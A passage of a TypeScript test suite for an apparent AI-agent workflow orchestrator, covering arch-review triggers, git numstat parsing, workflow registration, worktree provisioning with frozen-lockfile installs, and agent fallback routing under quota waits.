      value: { stage: "pr" as const, createdAt: "2026-12-13T08:00:00Z" },
    }));
    const first = sliceRetroBatch(burst, 12);
    assert.equal(first.batch.length, 12);
    assert.equal(first.remaining.length, 18);
    assert.equal(isRetroDue(first.remaining.map((r) => r.value), "2026-12-13T08:41:00Z", now), true);
    const second = sliceRetroBatch(first.remaining, 12);
    assert.equal(second.batch.length, 12);
    assert.equal(second.remaining.length, 6);
    assert.equal(isRetroDue(second.remaining.map((r) => r.value), "2026-12-13T08:41:00Z", now), false);
  });

  it("enforces 30-day dismissal cooldown and normalizes fingerprints", () => {
    const now = Date.parse("2026-12-13T08:41:00Z");
    assert.equal(isDismissedActive("2026-12-01T00:00:00Z", now), true);
    assert.equal(isDismissedActive("2026-11-01T00:00:00Z", now), false);
    assert.equal(findingFingerprint("Flaky Playwright Timeout!"), "flaky-playwright-timeout");
  });
});

describe("t3 workflows arch-review change signals & serialization", () => {
  it("filters product source files and parses git numstat while excluding Renovate and recorded SHAs", () => {
    assert.equal(isProductSourceFile("src/orders/intake.ts"), true);
    assert.equal(isProductSourceFile("apps/web/components/BudgetChart.tsx"), true);
    assert.equal(isProductSourceFile("src/orders/intake.test.ts"), false);
    assert.equal(isProductSourceFile("src/__tests__/intake.ts"), false);
    assert.equal(isProductSourceFile("docs/adr/0001-auth.md"), false);
    assert.equal(isProductSourceFile("bun.lock"), false);
    assert.equal(isProductSourceFile(".github/workflows/ci.yml"), false);
    assert.equal(isProductSourceFile("vite.config.ts"), false);
    assert.equal(isProductSourceFile("src/types/env.d.ts"), false);
    assert.equal(normalizeGitNumstatPath("src/orders/{old.ts => new.ts}"), "src/orders/new.ts");
    assert.equal(normalizeGitNumstatPath("src/a.ts => src/b.ts"), "src/b.ts");

    const numstat = [
      "__COMMIT__aaa111\tsoodoh\tfeat: add order intake",
      "120\t10\tsrc/orders/intake.ts",
      "80\t5\tsrc/orders/intake.test.ts",
      "200\t0\tREADME.md",
      "__COMMIT__bbb222\trenovate[bot]\tchore(deps): bump drizzle",
      "500\t500\tsrc/db/client.ts",
      "__COMMIT__ccc333\tsoodoh\trefactor: deepen billing module",
      "450\t300\tsrc/billing/invoice.ts",
      "__COMMIT__ddd444\tsoodoh\tfeat: split pricing",
      "90\t20\tsrc/orders/{legacy.ts => pricing.ts}",
    ].join("\n");

    const added = [
      "__COMMIT__aaa111",
      "src/orders/intake.ts",
      "src/orders/intake.test.ts",
      "__COMMIT__ccc333",
      "src/billing/invoice.ts",
    ].join("\n");

    // Exclude ccc333 (e.g. a previous arch-review PR merge commit) so it cannot self-trigger.
    const stats = parseProductGitDiff(numstat, added, ["ccc333"]);
    assert.deepEqual(stats.changedFiles, ["src/orders/intake.ts", "src/orders/pricing.ts"]);
    assert.deepEqual(stats.addedFiles, ["src/orders/intake.ts"]);
    assert.equal(stats.changedLines, 130 + 110);
    assert.equal(stats.productCommitCount, 2);
    assert.equal(stats.topHotspots[0]?.file, "src/orders/intake.ts");
    assert.equal(stats.topHotspots[0]?.added, true);
  });

  it("evaluates temporally agnostic arch-review readiness and change bars", () => {
    const makeDiff = (changedCount: number, addedCount: number, changedLines: number) => ({
      changedFiles: Array.from({ length: changedCount }, (_, i) => `src/m${i}/index.ts`),
      addedFiles: Array.from({ length: addedCount }, (_, i) => `src/m${i}/index.ts`),
      changedLines,
      productCommitCount: Math.max(1, changedCount),
      topHotspots: [],
      recentSubjects: [],
    });

    // Idle repo or small spec does not fire.
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(0, 0, 0),
        completedSpecCount: 0,
        openArchIssueCount: 0,
        hasActiveWork: false,
      }).due,
      false,
    );
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(3, 1, 90),
        completedSpecCount: 1,
        openArchIssueCount: 0,
        hasActiveWork: false,
      }).due,
      false,
    );

    // Substantial completed spec fires immediately when repo is quiet and backlog is clear.
    const specDue = evaluateArchReviewDue({
      diff: makeDiff(7, 2, 420),
      completedSpecCount: 1,
      openArchIssueCount: 0,
      hasActiveWork: false,
    });
    assert.equal(specDue.due, true);
    assert.match(specDue.reason, /^completed-spec/);

    // Accumulated product churn fires even without a parent spec.
    const churnDue = evaluateArchReviewDue({
      diff: makeDiff(13, 2, 750),
      completedSpecCount: 0,
      openArchIssueCount: 0,
      hasActiveWork: false,
    });
    assert.equal(churnDue.due, true);
    assert.match(churnDue.reason, /^product-churn/);

    // New-module burst fires even when fewer total files changed.
    const burstDue = evaluateArchReviewDue({
      diff: makeDiff(5, 5, 450),
      completedSpecCount: 0,
      openArchIssueCount: 0,
      hasActiveWork: false,
    });
    assert.equal(burstDue.due, true);
    assert.match(burstDue.reason, /^new-module-burst/);

    // Open arch-review issues or active repo work block scanning.
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(15, 6, 900),
        completedSpecCount: 1,
        openArchIssueCount: 1,
        hasActiveWork: false,
      }).due,
      false,
    );
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(15, 6, 900),
        completedSpecCount: 1,
        openArchIssueCount: 0,
        hasActiveWork: true,
      }).due,
      false,
    );
  });

  it("serializes overlapping module refactors and round-trips arch-review file metadata", () => {
    const blockers = computeFileOverlapBlockers([
      { draftId: "A1", files: ["src/orders/intake.ts"], blockedBy: [] },
      { draftId: "A2", files: ["src/billing/invoice.ts"], blockedBy: [] },
      { draftId: "A3", files: ["src/orders/pricing.ts"], blockedBy: ["A3", "A99"] },
    ]);
    // A2 is in a disjoint module directory -> runs in parallel with A1.
    // A3 shares `src/orders` with A1 -> serialized behind A1 (self/unknown deps ignored).
    assert.deepEqual(blockers, [[], [], ["A1"]]);

    const body = `## Problem\nShallow module.\n\n${formatArchReviewFilesMetadata(["src/orders/intake.ts", "./src/orders/pricing.ts"])}`;
    const extracted = extractFilesFromIssueBody(body);
    assert.deepEqual(extracted, ["src/orders/intake.ts", "src/orders/pricing.ts"]);
    assert.equal(hasHighFileOverlap(["src/orders/intake.ts"], extracted), true);
    assert.equal(hasHighFileOverlap(["src/billing/invoice.ts"], extracted), false);

    const now = Date.parse("2026-12-13T09:11:00Z");
    assert.equal(isArchDismissedActive("2026-11-01T00:00:00Z", now), true);
    assert.equal(isArchDismissedActive("2026-09-01T00:00:00Z", now), false);
  });
});

describe("t3 workflow loader contract", () => {
  it("loads agent-workflows.ts under Node type-stripping and registers all 9 unique workflows", async () => {
    const registered: Array<{
      readonly name: string;
      readonly version: number;
      readonly triggers: unknown[];
      readonly resumeAfter: ReadonlyArray<string>;
    }> = [];

    const schemaStub = {
      String: { kind: "String" },
      Number: { kind: "Number" },
      Boolean: { kind: "Boolean" },
      Void: { kind: "Void" },
      Null: { kind: "Null" },
      Unknown: { kind: "Unknown" },
      Struct: (fields: unknown) => ({ kind: "Struct", fields }),
      Array: (item: unknown) => ({ kind: "Array", item }),
      Literals: (values: unknown) => ({ kind: "Literals", values }),
      NullOr: (item: unknown) => ({ kind: "NullOr", item }),
      Union: (members: unknown) => ({ kind: "Union", members }),
      optional: (item: unknown) => ({ kind: "optional", item }),
      Record: (k: unknown, v: unknown) => ({ kind: "Record", k, v }),
    };

    const g = globalThis as Record<string, unknown>;
    const previous = {
      T3: g.T3,
      Effect: g.Effect,
      Schema: g.Schema,
      Option: g.Option,
      Duration: g.Duration,
      Schedule: g.Schedule,
    };

    g.Schema = schemaStub;
    g.Effect = { fn: (fn: unknown) => fn, gen: (fn: unknown) => fn };
    g.Option = { isNone: () => true, isSome: () => false };
    g.Duration = {};
    g.Schedule = { exponential: (x: string) => ({ exponential: x }) };
    g.T3 = {
      Tick: { kind: "Tick" },
      workflow: (
        name: string,
        options: { version: number; triggers?: unknown[]; resumeAfter?: ReadonlyArray<string> },
        body: unknown,
      ) => {
        const def = {
          name,
          version: options.version,
          triggers: options.triggers ?? [],
          resumeAfter: options.resumeAfter ?? [],
          asks: {},
          body,
        };
        registered.push(def);
        return def;
      },
      step: Object.assign(() => ({}), { try: () => ({}) }),
      agent: Object.assign(() => ({}), { try: () => ({}) }),
      ask: () => ({}),
      wait: () => ({}),
      sleep: () => ({}),
      invoke: () => ({}),
      within: () => ({}),
      title: () => ({}),
      tags: () => ({}),
      subject: () => ({}),
      stop: () => ({}),
      skip: () => ({}),
      start: () => ({}),
      runs: () => ({}),
      cancel: () => ({}),
      signal: () => ({}),
      signalAll: () => ({}),
      store: { entry: () => ({}), entries: () => ({}), transaction: () => ({}) },
      every: (interval: string) => ({ kind: "every", interval }),
      daily: (time: string) => ({ kind: "daily", time }),
      webhook: (name: string) => ({ kind: "webhook", name }),
      issues: {},
      pullRequests: {},
    };

    try {
      const mod = await import(`./workflows/agent-workflows.ts?test=${Date.now()}`);
      assert.ok(Array.isArray(mod.default), "agent-workflows.ts must default-export workflow array");
      assert.equal(registered.length, 9);
      assert.equal(mod.default.length, 9);

      const names = registered.map((w) => w.name).sort();
      assert.deepEqual(names, [
        "arch-review",
        "dispatcher",
        "implement",
        "pr-lifecycle",
        "retro",
        "smoke",
        "sweep",
        "to-tickets",
        "triage",
      ]);

      // Verify unique (name, version) pairs and expected triggers.
      const keys = new Set(registered.map((w) => `${w.name}@${w.version}`));
      assert.equal(keys.size, 9);
      assert.equal(registered.find((w) => w.name === "dispatcher")?.triggers.length, 1);
      assert.equal(registered.find((w) => w.name === "sweep")?.triggers.length, 1);
      assert.equal(registered.find((w) => w.name === "retro")?.triggers.length, 1);
      assert.equal(registered.find((w) => w.name === "arch-review")?.triggers.length, 1);

      // Durable workflows must configure resumeAfter beyond a 5-hour quota window (> 300 minutes).
      const durationMinutes = (text: string): number => {
        const match = /^(\d+)\s+(minute|minutes|hour|hours)$/.exec(text);
        assert.ok(match, `unexpected resumeAfter duration: ${text}`);
        const value = Number(match[1]);
        return match[2].startsWith("hour") ? value * 60 : value;
      };
      for (const wfName of [
        "triage",
        "to-tickets",
        "implement",
        "pr-lifecycle",
        "sweep",
        "retro",
        "arch-review",
      ]) {
        const wf = registered.find((w) => w.name === wfName);
        assert.ok(wf, `expected workflow ${wfName}`);
        const totalMinutes = wf.resumeAfter.reduce((sum, entry) => sum + durationMinutes(entry), 0);
        assert.ok(
          totalMinutes > 300,
          `expected ${wfName} resumeAfter (${totalMinutes}m) to exceed a 5-hour window`,
        );
      }
    } finally {
      Object.assign(g, previous);
    }
  });
});

describe("t3 workflows writable worktree provisioning", () => {
  async function withTempGitFixture(
    repoName: string,
    fn: (ctx: {
      readonly tmpRoot: string;
      readonly originDir: string;
      readonly seedDir: string;
      readonly projectDir: string;
      readonly t3HomeDir: string;
      readonly worktreesRootDir: string;
      readonly runQuiet: (cmd: string, args: string[], cwd?: string) => string;
    }) => Promise<void>,
  ): Promise<void> {
    const fs = await import("node:fs");
    const os = await import("node:os");
    const path = await import("node:path");
    const { execFileSync } = await import("node:child_process");

    const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "t3-worktree-test-"));
    try {
      const originDir = path.join(tmpRoot, "origin.git");
      const seedDir = path.join(tmpRoot, "seed");
      const projectDir = path.join(tmpRoot, repoName);
      const t3HomeDir = path.join(tmpRoot, "t3home");
      const worktreesRootDir = path.join(t3HomeDir, "worktrees");

      const runQuiet = (cmd: string, args: string[], cwd?: string) =>
        execFileSync(cmd, args, { cwd, stdio: "pipe", encoding: "utf8" });

      runQuiet("git", ["init", "--bare", "--initial-branch=main", originDir]);
      runQuiet("git", ["clone", originDir, seedDir]);
      runQuiet("git", ["-C", seedDir, "config", "user.name", "Test"]);
      runQuiet("git", ["-C", seedDir, "config", "user.email", "test@example.com"]);

      await fn({
        tmpRoot,
        originDir,
        seedDir,
        projectDir,
        t3HomeDir,
        worktreesRootDir,
        runQuiet,
      });
    } finally {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  }

  it("provisions a canonical worktree and runs bun install --frozen-lockfile when bun.lock exists", async () => {
    const fs = await import("node:fs");
    const path = await import("node:path");

    await withTempGitFixture("openbudget", async ({
      tmpRoot,
      originDir,
      seedDir,
      projectDir,
      t3HomeDir,
      worktreesRootDir,
      runQuiet,
    }) => {
      fs.mkdirSync(path.join(seedDir, "packages", "core"), { recursive: true });
      fs.writeFileSync(path.join(seedDir, ".gitignore"), "node_modules/\n");
      fs.writeFileSync(
        path.join(seedDir, "package.json"),
        JSON.stringify(
          {
            name: "fixture-monorepo",
            private: true,
            workspaces: ["packages/*"],
            dependencies: { "@fixture/core": "workspace:*" },
          },
          null,
          2,
        ),
      );
      fs.writeFileSync(
        path.join(seedDir, "packages", "core", "package.json"),
        JSON.stringify({ name: "@fixture/core", version: "1.0.0", main: "index.js" }, null, 2),
      );
      fs.writeFileSync(
        path.join(seedDir, "packages", "core", "index.js"),
        "export const ready = true;\n",
      );
      runQuiet("bun", ["install", "--lockfile-only"], seedDir);

      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "feat: initial workspace"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "main"]);
      const expectedSha = runQuiet("git", ["-C", seedDir, "rev-parse", "HEAD"]).trim();

      runQuiet("git", ["clone", "--single-branch", "--branch", "main", originDir, projectDir]);
      assert.equal(fs.existsSync(path.join(projectDir, "node_modules")), false);

      // Route T3CODE_HOME through a symlink to verify canonical realpath resolution (e.g. macOS /var -> /private/var).
      fs.mkdirSync(t3HomeDir, { recursive: true });
      const symlinkedT3Home = path.join(tmpRoot, "t3home-link");
      fs.symlinkSync(t3HomeDir, symlinkedT3Home);

      const provisioned = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        baseBranch: "main",
        branchSlug: "issue-455-Stop mutating bun.lock",
        env: { T3CODE_HOME: symlinkedT3Home },
      });

      assert.equal(provisioned.bunInstalled, true);
      assert.equal(provisioned.baseCommit, expectedSha);
      assert.equal(provisioned.worktreePath, fs.realpathSync.native(provisioned.worktreePath));
      assert.match(provisioned.branch, /^t3\/issue-455-stop-mutating-bun-lock-[0-9a-f]{6}$/);
      assert.equal(provisioned.branch.endsWith(".lock"), false);

      // Must match T3's 2-segment managed worktrees layout: <worktreesRoot>/<repoName>/t3-<token>.
      const rel = path.relative(fs.realpathSync.native(worktreesRootDir), provisioned.worktreePath);
      const segments = rel.split(path.sep);
      assert.equal(segments.length, 2);
      assert.equal(segments[0], "openbudget");
      assert.match(segments[1] ?? "", /^t3-[0-9a-f]{8}-[0-9a-f]{16}$/);

      const checkedOutBranch = runQuiet(
        "git",
        ["-C", provisioned.worktreePath, "branch", "--show-current"],
      ).trim();
      assert.equal(checkedOutBranch, provisioned.branch);

      // Workspace package link in node_modules proves bun install --frozen-lockfile ran before agent turn.
      assert.equal(
        fs.existsSync(
          path.join(provisioned.worktreePath, "node_modules", "@fixture", "core", "index.js"),
        ),
        true,
      );

      // Worktree must remain completely clean (bun.lock untouched).
      assert.equal(
        runQuiet("git", ["-C", provisioned.worktreePath, "status", "--porcelain"]).trim(),
        "",
      );

      // Replacing a failed attempt's worktree removes the old worktree directory and branch cleanly.
      const replacement = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        baseBranch: "main",
        branchSlug: "issue-455-retry",
        replaceWorktree: provisioned,
        env: { T3CODE_HOME: symlinkedT3Home },
      });
      assert.equal(fs.existsSync(provisioned.worktreePath), false);
      const branches = runQuiet("git", ["-C", projectDir, "branch", "--list"]);
      assert.equal(branches.includes(provisioned.branch), false);
      assert.equal(branches.includes(replacement.branch), true);
    });
  });

  it("skips bun install without bun.lock, fetches non-default PR branches into single-branch clones, and rolls back failed frozen-lockfile installs", async () => {
    const fs = await import("node:fs");
    const path = await import("node:path");

    await withTempGitFixture("repo", async ({
      originDir,
      seedDir,
      projectDir,
      t3HomeDir,
      worktreesRootDir,
      runQuiet,
    }) => {
      // 1. main branch has NO bun.lock -> bun install skipped cleanly.
      fs.writeFileSync(path.join(seedDir, "README.md"), "# Non-Bun repo\n");
      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "docs: readme only"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "main"]);

      // Clone project as single-branch on main (before any PR branches exist on origin).
      runQuiet("git", ["clone", "--single-branch", "--branch", "main", originDir, projectDir]);

      const noLock = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        baseBranch: "origin/main",
        branchSlug: "issue-10-docs",
        env: { T3CODE_HOME: t3HomeDir },
      });
      assert.equal(noLock.bunInstalled, false);
      assert.equal(fs.existsSync(path.join(noLock.worktreePath, "node_modules")), false);

      // 2. Push a valid Bun PR branch to origin (never fetched into single-branch projectDir yet).
      runQuiet("git", ["-C", seedDir, "checkout", "-b", "t3/valid-pr"]);
      fs.mkdirSync(path.join(seedDir, "packages", "core"), { recursive: true });
      fs.writeFileSync(path.join(seedDir, ".gitignore"), "node_modules/\n");
      fs.writeFileSync(
        path.join(seedDir, "package.json"),
        JSON.stringify(
          {
            name: "fixture",
            private: true,
            workspaces: ["packages/*"],
            dependencies: { "@fixture/core": "workspace:*" },
          },
          null,
          2,
        ),
      );
      fs.writeFileSync(
        path.join(seedDir, "packages", "core", "package.json"),
        JSON.stringify({ name: "@fixture/core", version: "1.0.0", main: "index.js" }, null, 2),
      );
      fs.writeFileSync(path.join(seedDir, "packages", "core", "index.js"), "export default 1;\n");
      runQuiet("bun", ["install", "--lockfile-only"], seedDir);
      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "feat: valid bun pr"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "t3/valid-pr"]);
      const validPrSha = runQuiet("git", ["-C", seedDir, "rev-parse", "HEAD"]).trim();

      const fixValid = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        baseBranch: "t3/valid-pr",
        branchSlug: "pr-41-ci-1",
        env: { T3CODE_HOME: t3HomeDir },
      });
      assert.equal(fixValid.baseCommit, validPrSha);
      assert.equal(fixValid.bunInstalled, true);
      assert.equal(
        fs.existsSync(path.join(fixValid.worktreePath, "node_modules", "@fixture", "core", "index.js")),
        true,
      );

      // 3. Push a branch with a drifted bun.lock -> fails AND rolls back worktree + branch + prunes worktrees.
      runQuiet("git", ["-C", seedDir, "checkout", "-b", "t3/broken-lock-pr"]);
      fs.writeFileSync(
        path.join(seedDir, "package.json"),
        JSON.stringify(
          {
            name: "fixture",
            private: true,
            workspaces: ["packages/*"],
            dependencies: { "@fixture/core": "workspace:*", "@fixture/missing": "workspace:*" },
          },
          null,
          2,
        ),
      );
      runQuiet("git", ["-C", seedDir, "add", "package.json"]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "chore: drifted lockfile"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "t3/broken-lock-pr"]);

      const beforeBranches = runQuiet("git", ["-C", projectDir, "branch", "--list"]).trim();
      await assert.rejects(
        () =>
          provisionWritableWorktreeAsync({
            projectPath: projectDir,
            baseBranch: "t3/broken-lock-pr",
            branchSlug: "pr-42-ci-1",
            env: { T3CODE_HOME: t3HomeDir },
          }),
        /bun install --frozen-lockfile failed/,
      );
      const afterBranches = runQuiet("git", ["-C", projectDir, "branch", "--list"]).trim();
      assert.equal(afterBranches, beforeBranches);
      const worktreeEntries = fs.readdirSync(path.join(worktreesRootDir, "repo"));
      assert.equal(worktreeEntries.length, 2); // only `noLock` and `fixValid` remain
    });
  });

  it("provisions existing_worktree after quota checks for writable implement/fix stages while skipping read-only triage, to-tickets, and review", async () => {
    const schemaStub = {
      String: { kind: "String" },
      Number: { kind: "Number" },
      Boolean: { kind: "Boolean" },
      Void: { kind: "Void" },
      Null: { kind: "Null" },
      Unknown: { kind: "Unknown" },
      Struct: (fields: unknown) => ({ kind: "Struct", fields }),
      Array: (item: unknown) => ({ kind: "Array", item }),
      Literals: (values: unknown) => ({ kind: "Literals", values }),
      NullOr: (item: unknown) => ({ kind: "NullOr", item }),
      Union: (members: unknown) => ({ kind: "Union", members }),
      optional: (item: unknown) => ({ kind: "optional", item }),
      Record: (k: unknown, v: unknown) => ({ kind: "Record", k, v }),
    };

    const g = globalThis as Record<string, unknown>;
    const previous = {
      T3: g.T3,
      Effect: g.Effect,
      Schema: g.Schema,
      Option: g.Option,
      Duration: g.Duration,
      Schedule: g.Schedule,
    };

    const runSyncGen = <A>(effect: T3WorkflowTypes.Effect<A>): A => {
      const iter = effect[Symbol.iterator]();
      let cur = iter.next();
      while (!cur.done) {
        cur = iter.next(cur.value);
      }
      return cur.value;
    };

    g.Schema = schemaStub;
    g.Effect = {
      fn: (fn: (...args: unknown[]) => Generator<unknown, unknown, unknown>) => (...args: unknown[]) => ({
        [Symbol.iterator]: () => fn(...args),
      }),
      gen: (fn: () => Generator<unknown, unknown, unknown>) => ({
        [Symbol.iterator]: () => fn(),
      }),
      tryPromise: () => ({}),
      fail: (err: unknown) => {
        throw err;
      },
    };
    g.Option = {
      isNone: (opt: { _tag: string }) => opt._tag === "None",
      isSome: (opt: { _tag: string }) => opt._tag === "Some",
    };
    g.Duration = {};
    g.Schedule = { exponential: (x: string) => ({ exponential: x }) };

    try {
      // 1. runAgentWithFallback: waits on quota FIRST, then provisions separate existing_worktree for primary & fallback.
      const events: string[] = [];
      const agentLaunches: Array<{ name: string; workspace: unknown; thread: unknown }> = [];
      const claimed = new Set<string>();
      let routeCalls = 0;
      let worktreeSeq = 0;

      g.T3 = {
        step: Object.assign(
          (name: string) => {
            assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
            claimed.add(name);
            events.push(`step:${name}`);
            let value: unknown;
            if (name.endsWith("-worktree")) {
              worktreeSeq++;
              value = {
                worktreePath: `/tmp/t3/worktrees/openbudget/t3-wt-${worktreeSeq}`,
                branch: `t3/issue-455-wt-${worktreeSeq}`,
                baseCommit: "abc1234",
                bunInstalled: true,
              };
            } else {
              routeCalls++;
              value =
                routeCalls === 1
                  ? { primary: null, fallback: null, readings: [], waitMs: 5 * 60_000 }
                  : {
                      primary: { instanceId: "claudeAgent", model: "claude-sonnet-5-5" },
                      fallback: { instanceId: "antigravity", model: "gemini-4-carbon-high" },
                      readings: [],
                    };
            }
            return {
              [Symbol.iterator]: function* () {
                return value;
              },
            };
          },
          {
            try: (name: string) => {
              assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
              claimed.add(name);
              events.push(`step.try:${name}`);
              return {
                [Symbol.iterator]: function* () {
                  return { outcome: "done", value: undefined };
                },
              };
            },
          },
        ),
        sleep: (name: string, duration: string) => {
          assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
          claimed.add(name);
          events.push(`sleep:${name}:${duration}`);
          return {
            [Symbol.iterator]: function* () {
              return undefined;
            },
          };
        },
        agent: {
          try: (name: string, options: { workspace?: unknown; thread?: unknown }) => {
            assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
            claimed.add(name);
            events.push(`agent:${name}`);
            agentLaunches.push({ name, workspace: options.workspace, thread: options.thread });
            const outcome =
              name === "implement-agent"
                ? { outcome: "failed", reason: "primary crashed" }
                : { outcome: "done", value: "ok", thread: { threadId: "t-fallback" } };
            return {
              [Symbol.iterator]: function* () {
                return outcome;
              },
            };
          },
        },
      };

      const fallbackRes = runSyncGen(
        runAgentWithFallback({
          name: "implement-agent",
          tier: "standard",
          seed: "soodoh/openbudget#455",
          project: "/home/dev/Projects/openbudget",
          brief: "implement",
          returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
          writableWorktree: {
            baseBranch: "main",
            branchSlug: "issue-455-frozen-lockfile",
          },
        }),
      );
      assert.equal(fallbackRes.outcome, "done");
      assert.deepEqual(events, [
        "step:implement-agent-route",
        "sleep:implement-agent-quota-wait-1:5 minutes",
        "step:implement-agent-route-2",
        "step:implement-agent-worktree",
        "agent:implement-agent",
        "step:implement-agent-fallback-worktree",
        "agent:implement-agent-fallback",
      ]);
      assert.deepEqual(agentLaunches[0]?.workspace, {
        type: "existing_worktree",
        worktreePath: "/tmp/t3/worktrees/openbudget/t3-wt-1",
        branch: "t3/issue-455-wt-1",
      });
      assert.deepEqual(agentLaunches[1]?.workspace, {
        type: "existing_worktree",
        worktreePath: "/tmp/t3/worktrees/openbudget/t3-wt-2",
        branch: "t3/issue-455-wt-2",
      });

      // Terminal failure cleans up the failed provisioned worktree via step.try("<name>-worktree-cleanup").
      events.length = 0;
      claimed.clear();
      g.T3 = {
        ...(g.T3 as Record<string, unknown>),
        agent: {
          try: (name: string) => {
            assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
            claimed.add(name);
            events.push(`agent:${name}`);
            return {
              [Symbol.iterator]: function* () {
                return { outcome: "failed", reason: "both models failed" };
              },
            };
          },
        },
      };
      const terminalFailRes = runSyncGen(
        runAgentWithFallback({
          name: "implement-agent",
          tier: "standard",
          seed: "soodoh/openbudget#455",
          project: "/home/dev/Projects/openbudget",
          brief: "implement",
          returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
          writableWorktree: {
            baseBranch: "main",
            branchSlug: "issue-455-frozen-lockfile",
          },
        }),
      );
      assert.equal(terminalFailRes.outcome, "failed");
      assert.deepEqual(events, [
        "step:implement-agent-route",
        "step:implement-agent-worktree",
        "agent:implement-agent",
        "step:implement-agent-fallback-worktree",
        "agent:implement-agent-fallback",
        "step.try:implement-agent-worktree-cleanup",
      ]);

      // 2. Stage-level verification across registered triage, to-tickets, implement, and pr-lifecycle workflows.
      const workflowsByName = new Map<
        string,
        { body: (payload: unknown, run: { id: string }) => T3WorkflowTypes.Effect<unknown> }
      >();
      const stageSteps: string[] = [];
      const stageAgents: Array<{ name: string; workspace: unknown; thread: unknown }> = [];

      let currentIssueLabels = ["needs-triage"];
      const stepMockValues = (name: string): unknown => {
        if (name === "load-issue" || name === "load-spec") {
          return {
            number: 455,
            title: "Run bun install --frozen-lockfile",
            body: "Details",
            url: "https://github.com/soodoh/openbudget/issues/455",
            state: "OPEN",
            author: "soodoh",
            labels: currentIssueLabels,
            updatedAt: "2026-12-13T18:00:00Z",
            createdAt: "2026-12-13T18:00:00Z",
          };
        }
        if (name === "check-relations") return { openBlockers: [], subIssueCount: 0 };
        if (name === "check-existing-pr") return null;
        if (name.endsWith("-route")) {
          return {
            primary: { instanceId: "claudeAgent", model: "claude-sonnet-5-5" },
            fallback: null,
            readings: [],
          };
        }
        if (name.endsWith("-worktree")) {
          return {
            worktreePath: `/tmp/t3/worktrees/openbudget/${name}`,
            branch: `t3/${name}`,
            baseCommit: "deadbeef",
            bunInstalled: true,
          };
        }
        if (name.startsWith("pre-publish-guards") || name.startsWith("guard-")) {
          return {
            ok: true,
            reason: "ok",
            commitsAhead: 1,
            changedFiles: ["src/index.ts"],
            protectedFiles: [],
            hasConflictMarkers: false,
          };
        }
        if (name === "push-and-open-pr" || name.startsWith("push-")) {
          return {
            number: 500,
            url: "https://github.com/soodoh/openbudget/pull/500",
            headSha: "111122223333",
          };
        }
        if (name === "load-pr-initial" || name.startsWith("reload-pr-")) {
          return {
            number: 500,
            title: "feat: budget",
            body: "Closes #455",
            url: "https://github.com/soodoh/openbudget/pull/500",
            state: "OPEN",
            isDraft: false,
            author: "soodoh",
            isCrossRepository: false,
            headRefName: "t3/issue-455",
            headRefOid: "111122223333",
            baseRefName: "main",
            mergeable: "MERGEABLE",
            updatedAt: "2026-12-13T18:00:00Z",
            labels: [],
          };
        }
        if (name === "load-linked-issues") return { context: "", labels: [] };
        if (name.startsWith("read-failed-checks-")) return "- test: FAILURE";
        if (name.startsWith("inspect-diff-")) {
          return {
            headSha: "111122223333",
            patchId: "patch-1",
            changedFiles: ["src/index.ts"],
            protectedFiles: [],
            renovateExempt: false,
          };
        }
        if (name.startsWith("check-carry-review-")) return false;
        if (name.startsWith("verify-open-before-")) return "OPEN";
        if (name === "create-sub-issues") return [];
        return undefined;
      };

      let waitChecksRound = 0;
      let reviewRound = 0;
      g.T3 = {
        Tick: { kind: "Tick" },
        workflow: (
          name: string,
          _options: unknown,
          body: (payload: unknown, run: { id: string }) => T3WorkflowTypes.Effect<unknown>,
        ) => {
          const def = { name, version: 1, body };
          workflowsByName.set(name, def);
          return def;
        },
        step: Object.assign(
          (name: string) => {
            stageSteps.push(name);
            const val = stepMockValues(name);
            return {
              [Symbol.iterator]: function* () {
                return val;
              },
            };
          },
          {
            try: (name: string) => {
              stageSteps.push(name);
              return {
                [Symbol.iterator]: function* () {
                  return { outcome: "done", value: undefined };
                },
              };
            },
          },
        ),
        agent: Object.assign(() => ({}), {
          try: (name: string, options: { workspace?: unknown; thread?: unknown }) => {
            stageAgents.push({ name, workspace: options.workspace, thread: options.thread });
            let value: unknown = {};
            if (name === "triage-agent") {
              value = {
                nextRole: "ready-for-human",
                isSpec: false,
                needsStrongModel: false,
                blockerIssueNumbers: [],
                summary: "triaged",
                runNotes: "",
              };
            } else if (name === "plan-tickets") {
              value = { summary: "plan", tickets: [], runNotes: "" };
            } else if (name === "implement-agent") {
              value = {
                outcome: "implemented",
                branch: "t3/implement-agent-worktree",
                headSha: "111122223333",
                prTitle: "feat: test",
                summary: "done",
                runNotes: "",
              };
            } else if (name.startsWith("review-")) {
              reviewRound++;
              value = {
                verdict: reviewRound === 1 ? "changes" : "pass",
                summary: "review",
                findings: reviewRound === 1 ? ["fix edge case"] : [],
                runNotes: "",
              };
            } else if (name.startsWith("fix-")) {
              value = {
                outcome: "fixed",
                branch: `t3/${name}-worktree`,
                headSha: "444455556666",
                summary: "fixed",
                runNotes: "",
              };
            }
            return {
              [Symbol.iterator]: function* () {
                return { outcome: "done", value, thread: { threadId: `thread-${name}` } };
              },
            };
          },
        }),
        ask: () => ({
          [Symbol.iterator]: function* () {
            return { _tag: "None" };
          },
        }),
        wait: () => ({}),
        sleep: () => ({
